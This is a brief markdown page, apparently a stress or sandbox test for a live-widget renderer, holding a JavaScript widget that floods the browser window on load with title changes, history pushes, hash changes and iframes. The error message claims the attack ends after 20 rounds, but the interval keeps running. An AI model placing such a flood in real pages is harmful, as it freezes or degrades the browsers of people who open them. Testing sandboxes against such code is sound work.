# Drown the window in events

```live
type: widget
caption: Tries to load pages, and changes its address and its title without a pause.
---
export function render() {
  let rounds = 0;
  setInterval(() => {
    if (++rounds === 20) setTimeout(() => { throw new Error('The attack ended.'); });
    for (let i = 0; i < 100; i++) {
      document.title = String(i);
      try { history.pushState(null, '', `#${i}`); } catch {}
      try { location.hash = i; } catch {}
      try {
        const frame = document.createElement('iframe');
        frame.srcdoc = 'x';
        document.body.append(frame);
        setTimeout(() => frame.remove(), 50);
      } catch {}
    }
  }, 5);
}
```
